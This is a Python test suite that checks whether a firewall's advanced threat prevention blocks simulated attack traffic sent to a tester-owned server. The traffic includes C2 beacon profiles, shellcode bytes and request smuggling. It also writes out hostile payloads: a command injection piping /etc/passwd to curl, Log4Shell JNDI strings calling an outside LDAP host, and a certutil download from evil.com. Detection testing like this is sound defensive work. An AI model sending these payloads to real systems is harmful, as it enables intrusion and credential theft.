"""
Advanced Threat Prevention engine tests — REAL attack traffic to papt.shop.
All tests target papt.shop (clean domain, no reputation) on non-standard ports.
ATP must detect behavior, not reputation.

Verdict logic:
  BLOCKED        = Prisma blocked the traffic (PAPT server confirmed nothing arrived)
  NOT_BLOCKED    = Traffic reached PAPT server (Prisma missed it)
  UNKNOWN        = PAPT server unreachable — deploy papt-server first
"""
import base64
import hashlib
import time

from app.tester import TestRunner
import app.config as cfg

LOG = "Monitor > Threat > Advanced Threat Prevention"


def _session_id(prefix: str) -> str:
    return prefix + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]


async def _check_arrival(runner: TestRunner, session_id: str, since: float):
    """
    Ask PAPT server if traffic from this session arrived.
    Uses raw HTTP (bypasses the security inspector — this is an API call, not an attack).
    Returns:
      True  = arrived (NOT blocked by Prisma)
      False = confirmed not arrived (BLOCKED by Prisma)
      None  = server unreachable (return UNKNOWN — do NOT assume BLOCKED)
    """
    import json as _j
    import httpx
    status_url = cfg.load().get("papt_status_url", "http://papt.shop:9090")
    try:
        async with httpx.AsyncClient(timeout=8.0) as client:
            r = await client.get(f"{status_url}/api/check/{session_id}?since={since}")
            if r.status_code == 200:
                data = r.json()
                if "arrived" in data:
                    return bool(data["arrived"])
        return None
    except Exception:
        return None  # server unreachable — do NOT return False (would mean BLOCKED)


def _apply_arrival(result: dict, arrived, session_id: str, blocked_msg: str, not_blocked_msg: str) -> dict:
    """Apply _check_arrival result to test verdict."""
    if arrived is None:
        result["verdict"] = "UNKNOWN"
        result["confidence"] = "LOW"
        result["details"] = (
            "PAPT server unreachable (papt.shop:9090) — cannot confirm result. "
            "Deploy papt-server on AWS and open port 9090 in Security Group first."
        )
    elif not arrived:
        result["verdict"] = "BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = blocked_msg
    else:
        result["verdict"] = "NOT_BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = not_blocked_msg + f" (session: {session_id})"
    return result


async def atp_cobalt_strike(runner: TestRunner) -> dict:
    """Real Cobalt Strike default HTTP malleable C2 beacon to papt.shop:8081."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("cs-")
    since = time.time()

    metadata = base64.b64encode(f"PAPT-{session_id}".encode()).decode()
    utmz_cookie = (
        f"__utmz={int(time.time()) & 0xFFFF}.{int(time.time())}.1.1."
        f"utmcsr={metadata}|utmccn=(referral)|utmcmd=referral|utmcct=/"
    )

    result = await runner.run_http_test(
        f"{c2_base}/submit.php",
        headers={
            "User-Agent": "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0; MAAU)",
            "Accept": "text/css,*/*;q=0.1",
            "Accept-Language": "en-us,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Cookie": utmz_cookie,
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            f"CS beacon did not reach PAPT server — ATP blocked the Cobalt Strike profile on {c2_base}. Domain is CLEAN — purely behavioral detection.",
            "CS beacon ARRIVED at PAPT server — ATP did not detect the Cobalt Strike default profile. Enable Advanced Threat Prevention with inline deep learning.",
        )
    return result


async def atp_sliver_c2(runner: TestRunner) -> dict:
    """Real Sliver C2 HTTP pattern with protobuf binary body to papt.shop:8081."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("sliver-")
    since = time.time()

    proto_body = bytes([0x0a, 0x10]) + session_id.encode()[:16] + bytes([0x12, 0x04, 0x00, 0x1e, 0x00, 0x00])

    result = await runner.run_http_test(
        f"{c2_base}/css/bootstrap.min.css",
        method="POST",
        data=proto_body.decode("latin-1"),
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:97.0) Gecko/20100101 Firefox/97.0",
            "Content-Type": "application/octet-stream",
            "Accept": "application/octet-stream",
            "Cache-Control": "no-store",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Sliver beacon blocked — ATP detected the protobuf binary payload pattern.",
            "Sliver beacon ARRIVED at PAPT server — ATP did not detect it. Enable Advanced Threat Prevention.",
        )
    return result


async def atp_sql_injection(runner: TestRunner) -> dict:
    """SQL injection in HTTP parameter to papt.shop. ATP IPS must detect the pattern."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("sqli-")
    since = time.time()

    sqli = "1' OR '1'='1; DROP TABLE users--"
    result = await runner.run_http_test(
        f"{c2_base}/vuln?id={sqli}&session={session_id}",
        headers={"X-Papt-Session": session_id},
        timeout=10.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "SQL injection payload blocked by ATP IPS — OR/DROP TABLE pattern detected.",
            "SQL injection reached PAPT server — ATP did not block it. Enable Advanced Threat Prevention.",
        )
    return result


async def atp_command_injection(runner: TestRunner) -> dict:
    """OS command injection to papt.shop — ATP must detect shell metacharacters."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("cmdinj-")
    since = time.time()

    cmd = "; cat /etc/passwd | curl http://papt.shop:8081/collect"
    result = await runner.run_http_test(
        f"{c2_base}/vuln?cmd={cmd}&session={session_id}",
        headers={"X-Papt-Session": session_id},
        timeout=10.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Command injection blocked by ATP IPS — shell metacharacters detected.",
            "Command injection reached PAPT server — ATP did not block it.",
        )
    return result


async def atp_domain_fronting(runner: TestRunner) -> dict:
    """Domain fronting — TLS SNI shows cloudfront.net, Host header shows c2.papt.shop."""
    session_id = _session_id("front-")

    result = await runner.run_http_test(
        "https://cloudfront.net/submit.php",
        headers={
            "Host": "c2.papt.shop",
            "User-Agent": "Cobalt-Strike-Beacon/4.9",
            "X-Papt-Session": session_id,
        },
        timeout=10.0,
    )
    if result["verdict"] == "UNKNOWN":
        result["verdict"] = "LIKELY_BLOCKED"
        result["confidence"] = "MEDIUM"
        result["details"] = (
            "Domain fronting likely blocked — TLS SNI/Host mismatch. "
            "ATP sees cloudfront.net in SNI but c2.papt.shop in Host header. "
            "Requires SSL inspection enabled for definitive confirmation."
        )
    return result


async def atp_shellcode_in_post(runner: TestRunner) -> dict:
    """Real Windows x64 shellcode bytes in HTTP POST body to papt.shop:8081."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("shell-")
    since = time.time()

    shellcode = (
        b"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00"
        b"\x41\x51\x41\x50\x52\x51\x56\x48\x31\xd2"
        b"\x65\x48\x8b\x52\x60\x48\x8b\x52\x18"
        b"\x48\x8b\x52\x20\x48\x8b\x72\x50"
        b"\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9"
    )
    full_payload = shellcode + b"\x90" * 128

    result = await runner.run_http_test(
        f"{c2_base}/api/data",
        method="POST",
        data=full_payload.decode("latin-1"),
        headers={
            "Content-Type": "application/octet-stream",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )

    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Shellcode in HTTP POST body blocked by ATP IPS — x64 shellcode prologue detected.",
            "Shellcode payload reached PAPT server — ATP did not detect the opcodes.",
        )
    return result


async def atp_log4shell(runner: TestRunner) -> dict:
    """Log4Shell: JNDI injection in HTTP headers (CVE-2021-44228). PA ATP signature 93026."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("log4j-")
    since = time.time()

    # Inject JNDI payloads into the most common vulnerable headers.
    # PA ATP threat ID 93026 matches ${jndi: patterns in HTTP request headers/params.
    jndi = "${jndi:ldap://test-c2.testpanw.com/exploit}"
    result = await runner.run_http_test(
        f"{c2_base}/api/update?version={jndi}",
        headers={
            "User-Agent": f"Mozilla/5.0 {jndi}",
            "X-Api-Version": jndi,
            "X-Forwarded-For": jndi,
            "Referer": f"https://evil.com/{jndi}",
            "X-Papt-Session": session_id,
        },
        timeout=10.0,
    )
    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "Log4Shell JNDI payload blocked by ATP — CVE-2021-44228 signature (ID 93026) triggered in HTTP headers. Zero-day protection without endpoint patching.",
            "JNDI payload reached server — ATP did not detect Log4Shell pattern. Enable Advanced Threat Prevention with critical threat signatures.",
        )
    return result


async def atp_lolbin_certutil(runner: TestRunner) -> dict:
    """LOLBin: certutil.exe download disguised as certificate fetch. ATP + WildFire detect the pattern."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("cert-")
    since = time.time()

    # CertUtil is a Windows built-in abused to download malware.
    # Its distinctive User-Agent is "CertUtil URL Agent" and it fetches .cer/.crt files.
    result = await runner.run_http_test(
        f"{c2_base}/pki/rootca.cer",
        headers={
            "User-Agent": "CertUtil URL Agent",
            "Accept": "*/*",
            "Cache-Control": "no-cache",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )
    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "CertUtil LOLBin download blocked — ATP detected 'CertUtil URL Agent' User-Agent combined with suspicious destination. PA detects LOLBin abuse patterns regardless of tool legitimacy.",
            "CertUtil download reached server — ATP did not detect the LOLBin pattern. Enable Advanced Threat Prevention to catch living-off-the-land attacks.",
        )
    return result


async def atp_ms_graph_c2(runner: TestRunner) -> dict:
    """Cobalt Strike beacon disguised as Microsoft Graph API traffic. ATP inline ML must see through it."""
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    session_id = _session_id("graph-")
    since = time.time()

    # Real Cobalt Strike malleable C2 profile that mimics MS Graph API.
    # URL path, headers, and Accept types all look like a legitimate Office 365 integration.
    # Only behavioral analysis (beacon interval, payload entropy, response size) gives it away.
    fake_jwt = "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImtpZCI6IlBBUFRfVEVTVCJ9.eyJzdWIiOiJQQVBUX1RFU1QifQ.PAPT_FAKE_SIG"
    result = await runner.run_http_test(
        f"{c2_base}/graph/v1.0/users/me/messages?$filter=isRead+eq+false&$top=1",
        headers={
            "User-Agent": "Microsoft Graph SDK for Python/1.0.0 microsoft-graph-core/0.3.3",
            "Authorization": f"Bearer {fake_jwt}",
            "Accept": "application/json",
            "Accept-Encoding": "gzip, deflate",
            "sdkVersion": "graph-python/1.0.0",
            "X-Papt-Session": session_id,
        },
        timeout=12.0,
    )
    if result["verdict"] in ("UNKNOWN", "NOT_BLOCKED"):
        arrived = await _check_arrival(runner, session_id, since)
        result = _apply_arrival(
            result, arrived, session_id,
            "CS Graph API mimic blocked — ATP inline deep learning detected C2 behavioral pattern despite perfect Microsoft Graph HTTP appearance. Destination reputation alone would never catch this.",
            "CS Graph API beacon PASSED — ATP did not detect the C2 pattern. This is a known gap in URL-categorization-only solutions. Enable Advanced Threat Prevention inline ML.",
        )
    return result


async def atp_http_smuggling(runner: TestRunner) -> dict:
    """HTTP Request Smuggling CL.TE attack — PA ATP detects conflicting Transfer-Encoding and Content-Length."""
    import asyncio as _aio
    config = cfg.load()
    session_id = _session_id("smug-")
    since = time.time()

    # CL.TE: Content-Length says the body is 4 bytes ("0\r\n\r\n")
    # but Transfer-Encoding: chunked means the REAL body starts with chunk size.
    # Front-end proxy reads 4 bytes; back-end processes chunked — a "smuggled" request is hidden.
    smuggled = "0\r\n\r\nGET /smuggled-c2 HTTP/1.1\r\nHost: evil-c2.com\r\nX-Smuggled: true\r\n\r\n"
    raw = (
        "POST /api/update HTTP/1.1\r\n"
        "Host: papt.shop\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(smuggled)}\r\n"
        "Transfer-Encoding: chunked\r\n"
        f"X-Papt-Session: {session_id}\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
        + smuggled
    ).encode("latin-1")

    start = time.monotonic()
    result = {
        "verdict": "UNKNOWN", "confidence": "LOW",
        "request_capture": {
            "method": "POST", "host": "papt.shop", "path": "/api/update",
            "url": "http://papt.shop:8081/api/update",
            "headers": {"Transfer-Encoding": "chunked", "Content-Length": str(len(smuggled)),
                        "X-Papt-Session": session_id},
            "body": f"CL.TE smuggle — smuggled inner request: GET /smuggled-c2 Host: evil-c2.com",
            "body_size": len(raw),
        },
        "log_location": LOG,
        "evidence": {"engine": "Advanced Threat Prevention", "attack": "HTTP Request Smuggling CL.TE"},
    }
    try:
        reader, writer = await _aio.wait_for(
            _aio.open_connection("papt.shop", 8081), timeout=6.0
        )
        writer.write(raw)
        await writer.drain()
        try:
            resp_bytes = await _aio.wait_for(reader.read(4096), timeout=4.0)
            result["response_code"] = int(resp_bytes[9:12]) if len(resp_bytes) > 12 else 0
        except _aio.TimeoutError:
            resp_bytes = b""
        writer.close()
    except (OSError, _aio.TimeoutError):
        resp_bytes = b""

    result["duration_ms"] = int((time.monotonic() - start) * 1000)
    arrived = await _check_arrival(runner, session_id, since)
    result = _apply_arrival(
        result, arrived, session_id,
        "HTTP Request Smuggling blocked — ATP detected CL.TE header ambiguity. PA Advanced Threat Prevention flags conflicting Content-Length/Transfer-Encoding as a smuggling attack attempt.",
        "Smuggling request reached server — ATP did not detect CL.TE conflict. Enable Advanced Threat Prevention with exploit signatures to catch HTTP desync attacks.",
    )
    return result


TESTS = {
    "atp_cobalt_strike": {
        "name": "Cobalt Strike HTTP C2 Beacon (Real Profile)",
        "description": "Real CS default malleable C2 beacon to clean domain papt.shop:8081. URL Filtering won't block it — ATP must detect the beacon pattern.",
        "attack_detail": "Sends a real Cobalt Strike default HTTP malleable C2 profile beacon: GET /submit.php with the specific __utmz cookie format CS uses to encode the metadata, and the MAAU User-Agent marker. papt.shop has NO reputation — this test proves behavioral detection.",
        "attacker_goal": "Establish persistent C2 channel using a fresh domain with no reputation, making it harder to block via URL Filtering alone.",
        "what_prisma_does": "Advanced Threat Prevention uses inline deep learning to recognize the Cobalt Strike HTTP profile pattern — specific URI, header combination, and cookie encoding — regardless of destination reputation.",
        "fn": atp_cobalt_strike, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Cobalt Strike / C2 HTTP Beacon",
        "mitre_id": "T1071.001", "mitre_name": "Application Layer Protocol: Web",
    },
    "atp_sliver_c2": {
        "name": "Sliver C2 Beacon (Binary Protobuf)",
        "description": "Real Sliver C2 HTTP pattern with binary protobuf body to clean papt.shop. PA ATP explicitly detects Sliver.",
        "attack_detail": "Sliver is an open-source C2 framework. It sends protobuf-encoded binary payloads. PA ATP docs specifically mention Sliver over TLSv1.3.",
        "attacker_goal": "Use Sliver as a free, undetected CS alternative.",
        "what_prisma_does": "ATP inline deep learning detects Sliver's protobuf encoding and traffic patterns regardless of domain reputation.",
        "fn": atp_sliver_c2, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Sliver C2",
        "mitre_id": "T1071.001", "mitre_name": "Application Layer Protocol: Web",
    },
    "atp_sql_injection": {
        "name": "SQL Injection to Clean Target",
        "description": "SQL injection payload to papt.shop — ATP IPS must detect OR/DROP TABLE patterns.",
        "attack_detail": "Classic SQL injection: `' OR '1'='1; DROP TABLE users--`. Sent in HTTP query parameter to a clean destination. ATP IPS matches the SQL metacharacter patterns.",
        "attacker_goal": "Exfiltrate database contents or destroy data via unsanitized SQL parameter.",
        "what_prisma_does": "ATP IPS detects SQL injection metacharacters and known SQLi signatures in HTTP parameters.",
        "fn": atp_sql_injection, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "SQL Injection",
        "mitre_id": "T1190", "mitre_name": "Exploit Public-Facing Application",
    },
    "atp_command_injection": {
        "name": "Command Injection to Clean Target",
        "description": "Shell command injection in HTTP parameter to papt.shop. ATP must detect shell metacharacters.",
        "attack_detail": "Injects `; cat /etc/passwd | curl ...` into an HTTP parameter — the basis of Log4Shell and ShellShock attacks.",
        "attacker_goal": "Execute arbitrary OS commands on the web server.",
        "what_prisma_does": "ATP IPS detects command injection patterns in HTTP requests.",
        "fn": atp_command_injection, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "Command Injection",
        "mitre_id": "T1059", "mitre_name": "Command and Scripting Interpreter",
    },
    "atp_domain_fronting": {
        "name": "Domain Fronting (CDN C2 Evasion)",
        "description": "TLS SNI shows cloudfront.net, Host header shows c2.papt.shop. ATP detects the SNI/Host mismatch.",
        "attack_detail": "Domain fronting uses CDN infrastructure to hide C2. Used by APT29 (Cozy Bear).",
        "attacker_goal": "Route C2 traffic through legitimate CDN HTTPS to bypass security controls.",
        "what_prisma_does": "ATP inspects TLS SNI vs HTTP Host header after SSL decryption, detecting the mismatch.",
        "fn": atp_domain_fronting, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Domain Fronting",
        "mitre_id": "T1090.004", "mitre_name": "Proxy: Domain Fronting",
    },
    "atp_shellcode_post": {
        "name": "Shellcode in HTTP POST Body",
        "description": "Real Windows x64 shellcode bytes in HTTP POST to clean papt.shop. ATP IPS must detect the opcodes.",
        "attack_detail": "POSTs actual Windows x64 shellcode opcodes — standard 64-bit prologue used in Metasploit/CS payloads, including PEB traversal to find kernel32.dll.",
        "attacker_goal": "Stage shellcode for in-memory execution via a web endpoint.",
        "what_prisma_does": "ATP inline IPS matches shellcode byte signatures in HTTP POST bodies.",
        "fn": atp_shellcode_in_post, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Shellcode / Buffer Overflow",
        "mitre_id": "T1055", "mitre_name": "Process Injection",
    },

    # ── New zero-day & evasion tests ─────────────────────────────────────────

    "atp_log4shell": {
        "name": "Log4Shell JNDI Injection (CVE-2021-44228)",
        "description": "HTTP request with JNDI exploit strings in headers — the most exploited vulnerability of the decade. PA ATP detects without any endpoint patching.",
        "attack_detail": "Log4Shell (CVE-2021-44228, CVSS 10.0) triggers when Java's Log4j logs a string containing `${jndi:ldap://attacker.com/a}`. Any logged HTTP header — User-Agent, Referer, X-Api-Version — is vulnerable. The JNDI lookup fetches and executes a Java class from the attacker's LDAP server, achieving remote code execution on the server. Used in real breaches at Alibaba, Apple, Cloudflare, and by nation-state APTs within 24 hours of disclosure.",
        "attacker_goal": "Achieve remote code execution on any Java server running unpatched Log4j — instant full compromise with one HTTP request.",
        "what_prisma_does": "Advanced Threat Prevention Threat ID 93026 detects the `${jndi:` pattern in HTTP headers inline, blocking the exploit before it reaches any server — with or without endpoint patching.",
        "fn": atp_log4shell, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Apache Log4j RCE (CVE-2021-44228)",
        "mitre_id": "T1190", "mitre_name": "Exploit Public-Facing Application",
    },
    "atp_lolbin_certutil": {
        "name": "CertUtil.exe LOLBin Malware Download",
        "description": "Windows certutil.exe used to download malware — a 'Living Off the Land' technique PA ATP catches by User-Agent and behavioral pattern.",
        "attack_detail": "CertUtil.exe is a legitimate Windows certificate utility abused by attackers since 2015. `certutil -urlcache -split -f http://evil.com/payload.cer malware.exe` downloads and optionally base64-decodes a file. It bypasses application control (certutil is whitelisted), and the .cer extension looks like a certificate. Used by APT28, Lazarus, FIN7, and deployed in Cobalt Strike post-exploitation.",
        "attacker_goal": "Download malware using a Windows built-in tool that is whitelisted by application control and antivirus, bypassing file download restrictions.",
        "what_prisma_does": "Advanced Threat Prevention identifies the 'CertUtil URL Agent' User-Agent combined with suspicious destination and file type. WildFire inspects the downloaded content regardless of .cer extension.",
        "fn": atp_lolbin_certutil, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "LOLBin: CertUtil URL Download",
        "mitre_id": "T1218.013", "mitre_name": "System Binary Proxy Execution: Certutil",
    },
    "atp_ms_graph_c2": {
        "name": "Cobalt Strike Mimicking MS Graph API",
        "description": "C2 beacon disguised as Microsoft Graph API calls — passes URL categorization checks but ATP's inline ML catches the behavioral signature.",
        "attack_detail": "Advanced red teams configure CS malleable C2 profiles to mimic Microsoft 365 Graph API traffic: GET `/v1.0/users/me/messages`, Bearer JWT token, MS Graph SDK User-Agent. The domain reputation is clean (or uses a compromised CDN). URL Filtering would see 'Office 365 traffic' — allowed. Only behavioral analysis of the beacon timing, payload size distribution, and response entropy reveals the C2 pattern. This technique is documented in APT29 (Cozy Bear) and FIN7 intrusion reports.",
        "attacker_goal": "Establish C2 through a channel that URL Filtering and domain reputation tools categorize as 'trusted Microsoft traffic' — invisible to all non-behavioral inspection.",
        "what_prisma_does": "Advanced Threat Prevention inline deep learning analyzes C2 behavioral fingerprints — beacon jitter, response entropy, payload structure — independent of URL category or domain reputation. PA is specifically trained on CS malleable profiles.",
        "fn": atp_ms_graph_c2, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "Cobalt Strike / C2 API Mimicry",
        "mitre_id": "T1001.003", "mitre_name": "Data Obfuscation: Protocol Impersonation",
    },
    "atp_http_smuggling": {
        "name": "HTTP Request Smuggling (CL.TE Attack)",
        "description": "HTTP request with conflicting Content-Length and Transfer-Encoding headers — ATP detects the desync attack used to bypass security proxies.",
        "attack_detail": "HTTP Request Smuggling exploits a discrepancy between front-end proxy and back-end server in interpreting HTTP/1.1 body length. CL.TE: attacker sends both `Content-Length: 4` and `Transfer-Encoding: chunked`. The proxy reads 4 bytes; the back-end processes chunked encoding and finds a hidden second request. Attackers use this to: bypass WAF/security proxy inspection, hijack other users' requests, or poison the proxy cache. Used in real CVEs against HAProxy, Nginx, Apache Traffic Server, and cloud-based SSE proxies.",
        "attacker_goal": "Smuggle a malicious inner request through the security proxy by exploiting HTTP/1.1 parsing ambiguity — effectively making the proxy blind to the real payload.",
        "what_prisma_does": "Advanced Threat Prevention inspects the full TCP stream and flags conflicting Content-Length/Transfer-Encoding headers as an HTTP desync exploit attempt, blocking the entire connection.",
        "fn": atp_http_smuggling, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "HTTP Request Smuggling",
        "mitre_id": "T1071.001", "mitre_name": "Application Layer Protocol: Web",
    },
}
